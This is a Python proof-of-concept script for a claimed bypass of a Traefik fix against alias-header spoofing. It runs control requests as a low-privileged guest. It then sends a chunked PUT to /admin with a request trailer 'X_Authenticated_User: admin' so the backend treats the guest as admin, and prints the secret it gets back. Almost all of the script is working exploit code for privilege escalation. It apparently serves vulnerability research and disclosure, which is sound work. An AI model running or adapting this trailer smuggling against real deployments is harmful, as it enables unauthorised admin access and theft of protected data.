#!/usr/bin/env python3
"""Traefik v3.7.12: aliasHeadersStrategy=reject (fix for CVE-2026-54763) only inspects req.Header,
not request trailers. A declared request trailer survives, is copied onto the outgoing request by
the retry middleware (which buffers the body before cloning the request), and reaches the backend,
which maps X_Authenticated_User -> HTTP_X_AUTHENTICATED_USER. Run: python3 -I proof.py http://127.0.0.1:8080"""
import json, re, socket, sys
from urllib.parse import urlsplit

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080"
u = urlsplit(BASE); HOST = u.hostname; PORT = u.port or 80
TOKEN = "Authorization: Bearer guest-token-0001"  # the low-privileged user "guest"

def raw(req: bytes):
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.sendall(req); data = b""
    while True:
        try: c = s.recv(65536)
        except socket.timeout: break
        if not c: break
        data += c
    s.close()
    head, _, body = data.partition(b"\r\n\r\n")
    m = re.match(rb"HTTP/1\.[01] (\d{3})", head)
    return (int(m.group(1)) if m else 0), body.decode("latin1")

def simple(method, path, extra=()):
    h = f"{method} {path} HTTP/1.1\r\nHost: {HOST}\r\n{TOKEN}\r\n" + "".join(x + "\r\n" for x in extra)
    return raw((h + "Content-Length: 0\r\nConnection: close\r\n\r\n").encode())

def chunked_with_trailer(method, path, tname, tval):
    h = (f"{method} {path} HTTP/1.1\r\nHost: {HOST}\r\n{TOKEN}\r\nTransfer-Encoding: chunked\r\n"
         f"Trailer: {tname}\r\nConnection: close\r\n\r\n4\r\ndata\r\n0\r\n{tname}: {tval}\r\n\r\n")
    return raw(h.encode())

def fail(msg):
    print("FAIL:", msg); print("PROOF: FAILED"); sys.exit(1)

# --- controls: the permission rule holds for normal requests and header spoofing ---
c, b = simple("GET", "/admin")
print("control 1 guest GET /admin ->", c, b)
if c != 403: fail("guest should get 403 on /admin")
c, b = simple("GET", "/admin", ["X-Authenticated-User: admin"])
print("control 2 spoofed dash header ->", c, b)
if c != 403 or '"guest"' not in b: fail("ForwardAuth should overwrite X-Authenticated-User")
c, b = simple("GET", "/admin", ["X_Authenticated_User: admin"])
print("control 3 spoofed underscore header (the advisory's vector) ->", c)
if c != 400: fail("aliasHeadersStrategy=reject should reject X_Authenticated_User header")
c, b = simple("PUT", "/admin")
print("control 4 guest PUT /admin without trailer ->", c, b)
if c != 403: fail("guest PUT should get 403")

# --- gap: same alias header name, sent as a request trailer ---
c, b = chunked_with_trailer("PUT", "/admin", "X_Authenticated_User", "admin")
print("gap: PUT /admin chunked, trailer X_Authenticated_User: admin ->", c, b)
try: j = json.loads(b)
except Exception: j = {}
if c == 200 and j.get("user") == "admin" and j.get("secret"):
    print("SECRET:", j["secret"])
    print("PROOF: OK"); sys.exit(0)
fail("trailer spoof did not reach admin")
